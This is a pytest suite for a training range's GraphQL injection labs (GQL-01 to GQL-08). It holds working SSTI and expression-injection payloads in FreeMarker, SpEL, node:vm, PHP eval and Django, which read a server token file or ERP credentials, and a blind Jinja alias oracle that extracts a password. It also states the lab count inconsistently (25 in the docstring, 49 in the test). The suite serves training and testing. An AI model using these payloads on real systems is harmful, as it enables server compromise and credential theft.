"""GraphQL API labs (GQL-01 … GQL-08), end to end through NexaFlow's GraphQL endpoints on the gateway port.

For each lab:
  * vulnerable build: the legitimate call works, the documented exploit request solves the lab (validator);
  * secure build: the same request is blocked, the lab stays unsolved, and the legitimate call still works.
Plus the GraphQL surface itself: keys, introspection on /graphql and off (with suggestions) on /graphql/partner,
the rate limit on deliverability checks, malformed documents, the size limits and GET queries. And, over all 25
API labs, that every technique and every engine of the range is taught through an API.
"""
from __future__ import annotations

import base64
import json
import re
import string
import time

import pytest
import requests

from conftest import APP, ERP_KEY_RE, TIMEOUT, TOKEN_RE, App, manifests
from test_api_labs import api_key
from test_branding import TRAINING_WORDS

GRAPHQL = APP + "/graphql"
PARTNER = APP + "/graphql/partner"
TOKEN_PATH = "/srv/worker/secrets/node-token"
LAB = {
    "GQL-01": "api-gql-report-title", "GQL-02": "api-gql-template-fragment", "GQL-03": "api-gql-alias-oracle",
    "GQL-04": "api-gql-partner-suggestions", "GQL-05": "api-gql-column-input", "GQL-06": "api-gql-nested-layout",
    "GQL-07": "api-gql-approval-mutation", "GQL-08": "api-gql-transform-scalar",
}
REPORT_1 = base64.b64encode(b"Report:1").decode()          # "Aged receivables"


class Gql:
    """A GraphQL client with the account's API key (the X-API-Key header)."""

    def __init__(self, user: str | None = None):
        self.key = api_key(user) if user else ""

    def call(self, query: str, variables: dict | None = None, *, url: str = GRAPHQL, method: str = "POST",
             headers: dict | None = None) -> requests.Response:
        hdrs = {"X-API-Key": self.key} if self.key else {}
        hdrs.update(headers or {})
        if method == "GET":
            params = {"query": query, **({"variables": json.dumps(variables)} if variables is not None else {})}
            return requests.get(url, params=params, headers=hdrs, timeout=TIMEOUT)
        body = {"query": query, **({"variables": variables} if variables is not None else {})}
        return requests.post(url, json=body, headers=hdrs, timeout=TIMEOUT)


def data(r: requests.Response) -> dict:
    body = r.json()
    assert r.status_code == 200 and not body.get("errors"), r.text[:800]
    return body["data"]


def error(r: requests.Response) -> tuple[str, str]:
    """(extensions.code, message) of the response's only error."""
    errors = r.json().get("errors") or []
    assert len(errors) == 1, r.text[:800]
    return errors[0]["extensions"]["code"], errors[0]["message"]


@pytest.fixture(scope="module", autouse=True)
def back_to_vulnerable(validator):
    yield
    for lab_id in LAB.values():
        validator.mode(lab_id, "vulnerable")
        validator.reset(lab_id)


def assert_solved(validator, lab_id: str, timeout: float = 20) -> dict:
    state = validator.wait_solved(lab_id, timeout)
    assert state.get("solved"), f"{lab_id} not solved: {state.get('activity')}"
    return state


def assert_unsolved(validator, lab_id: str) -> dict:
    state = validator.settle(lab_id)
    assert not state.get("solved"), f"{lab_id} was solved on the patched build: {state.get('evidence')}"
    return state


# ----------------------------------------------------------------------------- GQL-01 report title (Jinja2)
INTROSPECT = ('{ __type(name: "Query") { fields { name args%s { name isDeprecated } } } }')
PREVIEW = "query P($id: ID!, $t: String) { reportPreview(id: $id, titleTemplate: $t) { rowCount html } }"


def _arg_names(r: requests.Response, field: str) -> set[str]:
    return {a["name"] for f in data(r)["__type"]["fields"] if f["name"] == field for a in f["args"]}


def _title(html: str) -> str:
    m = re.search(r'<h1 class="nf-report-title"[^>]*>(.*?)</h1>', html, re.S)
    assert m, html[:600]
    return m.group(1)


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_gql01_report_title_found_by_introspection(validator, mode):
    lab = LAB["GQL-01"]
    a, b = validator.fresh(lab, mode)["challenge"]["operands"]
    gql = Gql("leo.martins")
    assert _arg_names(gql.call(INTROSPECT % ""), "reportPreview") == {"id", "period"}
    assert _arg_names(gql.call(INTROSPECT % "(includeDeprecated: true)"), "reportPreview") == {
        "id", "period", "titleTemplate"}
    legit = data(gql.call(PREVIEW, {"id": REPORT_1}))["reportPreview"]
    assert _title(legit["html"]) == "Aged receivables" and legit["rowCount"] > 0
    assert _title(data(gql.call(PREVIEW, {"id": REPORT_1, "t": "Aged receivables (credit control)"}))
                  ["reportPreview"]["html"]) == "Aged receivables (credit control)"
    title = _title(data(gql.call(PREVIEW, {"id": REPORT_1, "t": "{{%d*%d}}" % (a, b)}))["reportPreview"]["html"])
    if mode == "vulnerable":
        assert title == str(a * b)
        assert_solved(validator, lab)
    else:
        assert title == "{{%d*%d}}" % (a, b)
        assert_unsolved(validator, lab)


def test_gql01_typing_the_answer_does_not_count(validator):
    lab = LAB["GQL-01"]
    a, b = validator.fresh(lab)["challenge"]["operands"]
    html = data(Gql("leo.martins").call(PREVIEW, {"id": REPORT_1, "t": f"Ref. {a * b}"}))["reportPreview"]["html"]
    assert str(a * b) in html
    assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- GQL-02 template fragment (Twig)
SEARCH = '{ search(text: "invoice issued") { __typename id ... on EmailTemplate { key name } } }'
SNIPPET = ("query T($id: ID!, $body: String) { node(id: $id) { ... on EmailTemplate { key "
           'preview(body: $body, customer: "KRD-10053") { subject html } } } }')


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_gql02_template_preview_behind_a_fragment(validator, mode):
    lab = LAB["GQL-02"]
    a, b = validator.fresh(lab, mode)["challenge"]["operands"]
    gql = Gql("tom.becker")
    r = gql.call('{ search(text: "invoice issued") { id preview { html } } }')
    assert error(r)[0] == "GRAPHQL_VALIDATION_FAILED" and "inline fragment on 'CustomerDocument' or 'EmailTemplate'" \
        in error(r)[1]
    found = [n for n in data(gql.call(SEARCH))["search"] if n["__typename"] == "EmailTemplate"]
    template_id = next(n["id"] for n in found if n["key"] == "invoice-issued")
    legit = data(gql.call(SNIPPET, {"id": template_id, "body": "Hello {customer.first_name}, thank you."}))["node"]
    assert legit["key"] == "invoice-issued" and "Hello Harry, thank you." in legit["preview"]["html"]
    html = data(gql.call(SNIPPET, {"id": template_id, "body": "Hello {customer.first_name}, {{%d*%d}}" % (a, b)}))[
        "node"]["preview"]["html"]
    assert "Hello Harry," in html
    if mode == "vulnerable":
        assert str(a * b) in html
        assert_solved(validator, lab)
    else:
        assert str(a * b) not in html and "{{%d*%d}}" % (a, b) in html
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- GQL-03 alias oracle (blind)
ALPHABET = string.ascii_lowercase + string.digits


def _limited(send) -> requests.Response:
    """Send a rate-limited request; when an earlier run used up the key's minute, wait it out once."""
    r = send()
    if r.status_code == 429:
        time.sleep(int(r.headers.get("Retry-After", "60")) + 1)
        r = send()
    return r


def _bit_aliases() -> str:
    """48 aliased checks: c<i>_<bit> is true when bit <bit> of password[i]'s position in a–z0–9 is set."""
    fields = []
    for i in range(8):
        for bit in range(6):
            chars = "".join(c for n, c in enumerate(ALPHABET) if n >> bit & 1)
            template = "{%% if tenant.mail_relay.password[%d] in '%s' %%}x{%% endif %%}" % (i, chars)
            fields.append(f"c{i}_{bit}: notificationDeliverable(template: {json.dumps(template)})")
    return "{ " + " ".join(fields) + " }"


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_gql03_aliases_extract_the_relay_password(validator, mode):
    lab = LAB["GQL-03"]
    validator.fresh(lab, mode)
    gql = Gql("priya.raman")
    probe = ('{ legit: notificationDeliverable(template: "Hello {{ approver.full_name }}, {{ request.number }} needs '
             'your approval.") empty: notificationDeliverable(template: "{% if false %}x{% endif %}") '
             'yes: notificationDeliverable(template: "{% if 7*7 == 49 %}x{% endif %}") '
             'no: notificationDeliverable(template: "{% if 7*7 == 50 %}x{% endif %}") }')
    assert data(_limited(lambda: gql.call(probe))) == {"legit": True, "empty": False, "yes": True, "no": False}
    r = _limited(lambda: gql.call(_bit_aliases()))
    assert r.status_code == 200 and r.headers["X-RateLimit-Limit"] == "10"
    if mode == "vulnerable":
        answers = data(r)
        assert len(answers) == 48
        secret = "".join(ALPHABET[sum(1 << bit for bit in range(6) if answers[f"c{i}_{bit}"])] for i in range(8))
        assert not validator.submit(lab, secret="zzzzzzzz").get("accepted")
        assert validator.submit(lab, secret=secret).get("accepted"), secret
        assert_solved(validator, lab)
    else:
        # no answer at all: the template context holds no relay password, so every question is an invalid template
        body = r.json()
        assert body["data"] is None and {e["extensions"]["code"] for e in body["errors"]} == {"INVALID_TEMPLATE"}
        assert not validator.submit(lab, secret="zzzzzzzz").get("accepted")
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- GQL-04 partner suggestions (Django)
HEADER = 'query H($t: String) { reportHeader(reportId: "%s", headerTemplate: $t) { title layout html } }' % REPORT_1
EXPLOIT_HEADER = "{{ org.settings.connectors.erp.credentials.api_key }}"


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_gql04_partner_header_found_by_suggestions(validator, mode):
    lab = LAB["GQL-04"]
    validator.fresh(lab, mode)
    gql = Gql("leo.martins")
    r = gql.call("{ __schema { queryType { name } } }", url=PARTNER)
    assert r.status_code == 400 and "introspection has been disabled" in r.json()["errors"][0]["message"]
    assert error(gql.call('{ reportPreview(id: "%s") { html } }' % REPORT_1, url=PARTNER))[1].endswith(
        "Did you mean 'reportHeader'?")
    assert "reportHeader(reportId:)" in error(gql.call("{ reportHeader { html } }", url=PARTNER))[1]
    assert error(gql.call('{ reportHeader(reportId: "%s", titleTemplate: "x") { html } }' % REPORT_1,
                          url=PARTNER))[1].endswith("Did you mean 'headerTemplate'?")
    saved = data(gql.call(HEADER, url=PARTNER))["reportHeader"]
    assert saved["layout"] == "Standard header" and saved["html"].startswith("<h1>Aged receivables</h1>")
    legit = data(gql.call(HEADER, {"t": "<h1>{{ report.title }}</h1><p>{{ org.settings.timezone }}</p>"},
                          url=PARTNER))["reportHeader"]
    assert legit == {"title": "Aged receivables", "layout": "custom",
                     "html": "<h1>Aged receivables</h1><p>Europe/London</p>"}
    r = gql.call(HEADER, {"t": EXPLOIT_HEADER}, url=PARTNER)
    html = data(r)["reportHeader"]["html"]
    if mode == "vulnerable":
        assert ERP_KEY_RE.fullmatch(html), html
        assert_solved(validator, lab)
    else:
        assert html == "" and not ERP_KEY_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- GQL-05 column input (PHP eval)
PREVIEW_REPORT = "query P($input: ReportInput!) { previewReport(input: $input) { columns rows { record values } } }"


def _columns(gql: Gql, *formulas: str) -> requests.Response:
    columns = [{"label": f"Column {i + 1}", "formula": f} for i, f in enumerate(formulas)]
    return gql.call(PREVIEW_REPORT, {"input": {"dataset": "invoices", "limit": 2, "columns": columns}})


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_gql05_formula_inside_an_input_object(validator, mode):
    lab = LAB["GQL-05"]
    validator.fresh(lab, mode)
    gql = Gql("marcus.lindqvist")
    rows = data(_columns(gql, "round({amount} * 0.2, 2)", "{days_overdue} > 30 ? 'Escalate' : 'Monitor'"))[
        "previewReport"]["rows"]
    assert len(rows) == 2
    for row in rows:
        vat, action = row["values"]
        assert abs(vat - row["record"]["amount"] * 0.2) < 0.006
        assert action == ("Escalate" if row["record"]["days_overdue"] > 30 else "Monitor")
    r = _columns(gql, f"file_get_contents('{TOKEN_PATH}')")
    if mode == "vulnerable":
        values = data(r)["previewReport"]["rows"][0]["values"]
        assert TOKEN_RE.fullmatch(values[0].strip()), values
        assert_solved(validator, lab)
    else:
        assert error(r) == ("INVALID_FORMULA", "Column 'Column 1': the formula is not valid.")
        assert not TOKEN_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- GQL-06 nested layout (FreeMarker)
DOCUMENTS = ('query D($layout: String) { customer(account: "KRD-10053") { name documents { title '
             "preview(layout: $layout) { html } } } }")
LAYOUT_EXPLOIT = ('<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>'
                  '${oc("java.util.Scanner", oc("java.io.File", "%s")).next()}' % TOKEN_PATH)


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_gql06_layout_argument_three_levels_down(validator, mode):
    lab = LAB["GQL-06"]
    validator.fresh(lab, mode)
    gql = Gql("aisha.khan")
    standard = data(gql.call(DOCUMENTS))["customer"]
    document = standard["documents"][0]
    assert standard["name"] == "Alder & Finch Engineering" and document["title"] in document["preview"]["html"]
    own = data(gql.call(DOCUMENTS, {"layout": "<h1>${document.title}</h1><p>${customer.name} ${7*7}</p>"}))
    assert own["customer"]["documents"][0]["preview"]["html"] == (
        f"<h1>{document['title']}</h1><p>Alder &amp; Finch Engineering 49</p>")
    r = gql.call(DOCUMENTS, {"layout": LAYOUT_EXPLOIT})
    if mode == "vulnerable":
        assert TOKEN_RE.fullmatch(data(r)["customer"]["documents"][0]["preview"]["html"].strip())
        assert_solved(validator, lab)
    else:
        assert error(r) == ("RENDER_FAILED", "The layout could not be rendered.")
        assert not TOKEN_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- GQL-07 approval mutation (SpEL)
SIMULATE = ("mutation S($input: RouteSimulationInput!) { simulateRoute(input: $input) { matched value "
            "request { amount department } } }")
CONDITION_EXPLOIT = f"T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('{TOKEN_PATH}'))"


def _simulate(gql: Gql, condition: str) -> requests.Response:
    return gql.call(SIMULATE, {"input": {"condition": condition, "amount": 30000, "department": "Finance"}})


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_gql07_condition_through_a_mutation(validator, mode):
    lab = LAB["GQL-07"]
    validator.fresh(lab, mode)
    gql = Gql("priya.raman")
    legit = data(_simulate(gql, "amount > 25000 and department == 'Finance'"))["simulateRoute"]
    assert legit == {"matched": True, "value": "true", "request": {"amount": 30000.0, "department": "Finance"}}
    assert data(_simulate(gql, "amount > 50000"))["simulateRoute"]["matched"] is False
    r = gql.call(SIMULATE.replace("mutation S", "query S"))
    assert error(r)[0] == "GRAPHQL_VALIDATION_FAILED"
    r = _simulate(gql, CONDITION_EXPLOIT)
    if mode == "vulnerable":
        assert TOKEN_RE.fullmatch(data(r)["simulateRoute"]["value"].strip())
        assert_solved(validator, lab)
    else:
        assert error(r) == ("INVALID_CONDITION", "The condition is not valid: unsupported expression.")
        assert not TOKEN_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- GQL-08 transform scalar (node:vm)
AUTOMATION = "query A($t: Transform) { automationPreview(event: INVOICE_PAID, transform: $t) { transform body } }"
SCRIPT_EXPLOIT = ("this.constructor.constructor('return process')().mainModule.require('fs')"
                  f".readFileSync('{TOKEN_PATH}', 'utf8')")


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_gql08_custom_scalar_takes_a_script_object(validator, mode):
    lab = LAB["GQL-08"]
    validator.fresh(lab, mode)
    gql = Gql("priya.raman")
    standard = data(gql.call(AUTOMATION))["automationPreview"]
    assert standard["transform"] == "standard" and standard["body"]["event"] == "invoice.paid"
    picked = data(gql.call('{ automationPreview(event: INVOICE_PAID, transform: {pick: ["invoice_number", '
                           '"amount"]}) { transform body } }'))["automationPreview"]
    assert picked["transform"] == "pick" and set(picked["body"]["data"]) == {"invoice_number", "amount"}
    r = gql.call(AUTOMATION, {"t": {"script": SCRIPT_EXPLOIT}})
    if mode == "vulnerable":
        assert TOKEN_RE.fullmatch(data(r)["automationPreview"]["body"].strip())
        assert_solved(validator, lab)
    else:
        assert error(r) == ("INVALID_TRANSFORM", "Script transforms are no longer supported. Use a built-in "
                                                 "transform or a pick or rename object.")
        assert not TOKEN_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- the GraphQL surface
def test_requests_need_a_valid_key():
    for url in (GRAPHQL, PARTNER):
        for headers in ({}, {"X-API-Key": "nfk_" + "0" * 32}, {"Authorization": "Bearer nfk_" + "1" * 32}):
            r = requests.post(url, json={"query": "{ __typename }"}, headers=headers, timeout=TIMEOUT)
            assert r.status_code == 401 and r.headers["WWW-Authenticate"].startswith("Bearer"), (url, headers)
            assert error(r)[0] == "UNAUTHENTICATED"
    r = requests.post(GRAPHQL, json={"query": "{ viewer { username } }"}, timeout=TIMEOUT,
                      headers={"Authorization": f"Bearer {api_key('leo.martins')}"})
    assert data(r) == {"viewer": {"username": "leo.martins"}}


def test_introspection_is_on_for_the_report_builder_and_off_for_partners():
    gql = Gql("dana.okafor")
    schema = data(gql.call("{ __schema { queryType { name } mutationType { name } types { name kind } } }"))
    kinds = {t["name"]: t["kind"] for t in schema["__schema"]["types"]}
    assert schema["__schema"]["mutationType"] == {"name": "Mutation"}
    assert kinds["Node"] == "INTERFACE" and kinds["Transform"] == "SCALAR" and kinds["ReportInput"] == "INPUT_OBJECT"
    for query in ("{ __schema { queryType { name } } }", '{ __type(name: "Query") { name } }'):
        r = gql.call(query, url=PARTNER)
        assert r.status_code == 400 and r.json()["errors"][0]["extensions"]["code"] == "GRAPHQL_VALIDATION_FAILED"
    assert data(gql.call("{ __typename partner { workspace } }", url=PARTNER))["partner"]["workspace"]
    assert error(gql.call("{ report { id } }", url=PARTNER))[1] == ("Cannot query field 'report' on type 'Query'. "
                                                                   "Did you mean 'reports'?")


def test_schema_documentation_and_developers_page_read_like_a_product():
    gql = Gql("dana.okafor")
    full = gql.call("""{ __schema { description types { name description fields(includeDeprecated: true) { name
      description args(includeDeprecated: true) { name description deprecationReason } } inputFields { name
      description } enumValues { name description } } } }""")
    texts = [json.dumps(data(full)), gql.call("{ reportPreview }", url=PARTNER).text]
    for text in texts:
        hits = sorted({m.group(0).lower() for m in TRAINING_WORDS.finditer(text)})
        assert not hits, hits
    developers = App("leo.martins").get("/developers").text
    assert "/graphql" in developers and "/graphql/partner" in developers
    for hidden in ("titleTemplate", "reportHeader", "headerTemplate"):
        assert hidden not in developers, hidden


def test_deliverability_checks_are_rate_limited_per_request_not_per_alias():
    gql = Gql("dana.okafor")
    first = _limited(lambda: gql.call('{ a: notificationDeliverable(template: "x") b: notificationDeliverable('
                                      'template: "{% if false %}x{% endif %}") }'))
    assert data(first) == {"a": True, "b": False} and first.headers["X-RateLimit-Limit"] == "10"
    left = int(first.headers["X-RateLimit-Remaining"])          # 9 on a fresh minute
    statuses = [gql.call('{ notificationDeliverable(template: "x") }').status_code for _ in range(left + 1)]
    assert statuses == [200] * left + [429]
    r = gql.call('{ c0: notificationDeliverable(template: "x") c1: notificationDeliverable(template: "y") }')
    assert r.status_code == 429 and int(r.headers["Retry-After"]) > 0
    assert error(r)[0] == "RATE_LIMITED" and r.json()["errors"][0]["extensions"]["retryAfter"] > 0
    assert data(gql.call("{ viewer { username } automationEvents { key } }"))["viewer"]["username"] == "dana.okafor"


def test_malformed_documents_and_requests():
    gql = Gql("leo.martins")
    r = gql.call("{ viewer { username }")
    assert r.status_code == 400 and error(r)[0] == "GRAPHQL_PARSE_FAILED"
    r = gql.call("{ viewer { password } }")
    assert r.status_code == 400 and error(r)[0] == "GRAPHQL_VALIDATION_FAILED"
    headers = {"X-API-Key": gql.key}
    r = requests.post(GRAPHQL, data="{ viewer { username } }", headers={**headers, "Content-Type": "text/plain"},
                      timeout=TIMEOUT)
    assert r.status_code == 415 and error(r)[0] == "BAD_REQUEST"
    r = requests.post(GRAPHQL, json=[{"query": "{ __typename }"}] * 2, headers=headers, timeout=TIMEOUT)
    assert r.status_code == 400 and "Batched requests" in error(r)[1]
    r = requests.post(GRAPHQL, data="{not json", headers={**headers, "Content-Type": "application/json"},
                      timeout=TIMEOUT)
    assert r.status_code == 400 and error(r)[0] == "BAD_REQUEST"


def test_depth_and_size_limits():
    gql = Gql("leo.martins")
    deep = ("{ invoices(first: 1) { customer { invoices(first: 1) { customer { invoices(first: 1) { customer { "
            "invoices(first: 1) { customer { id } } } } } } } } }")
    r = gql.call(deep)
    assert r.status_code == 400 and error(r) == ("QUERY_TOO_COMPLEX", "The query is nested more than 8 levels deep.")
    wide = "{ " + " ".join(f"p{i}: products {{ sku }}" for i in range(126)) + " }"
    r = gql.call(wide)
    assert r.status_code == 400 and error(r) == ("QUERY_TOO_COMPLEX", "The query selects more than 250 fields.")
    assert data(gql.call("{ invoices(first: 1) { customer { invoices(first: 1) { number } } } }"))


def test_get_queries_and_post_only_mutations():
    gql = Gql("priya.raman")
    out = data(gql.call("query C($n: Int) { viewer { username } customers(first: $n) { accountNumber } }", {"n": 2},
                        method="GET"))
    assert out["viewer"]["username"] == "priya.raman" and len(out["customers"]) == 2
    r = gql.call('mutation { simulateRoute(input: {condition: "true", amount: 1, department: "Finance"}) '
                 "{ matched } }", method="GET")
    assert r.status_code == 405 and error(r)[0] == "METHOD_NOT_ALLOWED" and r.headers["Allow"] == "POST"


# ----------------------------------------------------------------------------- every API lab
ENGINES = {"Jinja2": "Jinja2", "Django Templates": "Django Templates", "Twig": "Twig", "FreeMarker": "FreeMarker",
           "Python eval()": "Python", "node:vm": "JavaScript", "PHP eval()": "PHP", "SpEL": "Java SpEL"}


def _engine(name: str) -> str:
    return next(label for key, label in ENGINES.items() if key in name)


def test_api_labs_cover_every_technique_and_engine():
    api_labs = {lab_id: m for lab_id, m in manifests().items() if m["category"] in ("rest-api", "soap-api",
                                                                                     "graphql-api")}
    assert len(api_labs) == 49
    assert {m["technique"] for m in api_labs.values()} == {"advanced", "basic", "blind", "context", "expression",
                                                            "scripting"}
    assert {_engine(m["execution"]["engine"]) for m in api_labs.values()} == set(ENGINES.values())
    by_api = {kind: sorted(m["code"] for m in api_labs.values() if m["api"] == kind) for kind in ("rest", "soap",
                                                                                                    "graphql")}
    assert by_api == {"rest": sorted([f"REST-{n:02d}" for n in range(1, 10)] + [f"REST-VH-{n:02d}" for n in range(1, 5)]
                                     + [f"REST-INS-{n:02d}" for n in range(1, 5)]),
                      "soap": sorted([f"SOAP-{n:02d}" for n in range(1, 9)] + [f"SOAP-VH-{n:02d}" for n in range(1, 5)]
                                     + [f"SOAP-INS-{n:02d}" for n in range(1, 5)]),
                      "graphql": sorted([f"GQL-{n:02d}" for n in range(1, 9)] + [f"GQL-VH-{n:02d}" for n in range(1, 5)]
                                        + [f"GQL-INS-{n:02d}" for n in range(1, 5)])}
    levels = {(m["api"], m["difficulty"]) for m in api_labs.values()}
    counts = {key: sum(1 for m in api_labs.values() if (m["api"], m["difficulty"]) == key) for key in levels}
    assert counts == {("rest", "beginner"): 3, ("rest", "intermediate"): 3, ("rest", "advanced"): 3,
                      ("rest", "very-hard"): 4, ("rest", "insane"): 4,
                      ("soap", "beginner"): 3, ("soap", "intermediate"): 3, ("soap", "advanced"): 2,
                      ("soap", "very-hard"): 4, ("soap", "insane"): 4,
                      ("graphql", "beginner"): 2, ("graphql", "intermediate"): 3, ("graphql", "advanced"): 3,
                      ("graphql", "very-hard"): 4, ("graphql", "insane"): 4}
    gql = [m for m in api_labs.values() if m["api"] == "graphql"]
    assert all(m["application"]["entry_point"].startswith("/graphql") for m in gql)
    assert all(m["execution"]["worker"].startswith("api-gql-") and m["completion"]["operation"].startswith("api.gql.")
               for m in gql if m["difficulty"] not in ("very-hard", "insane"))
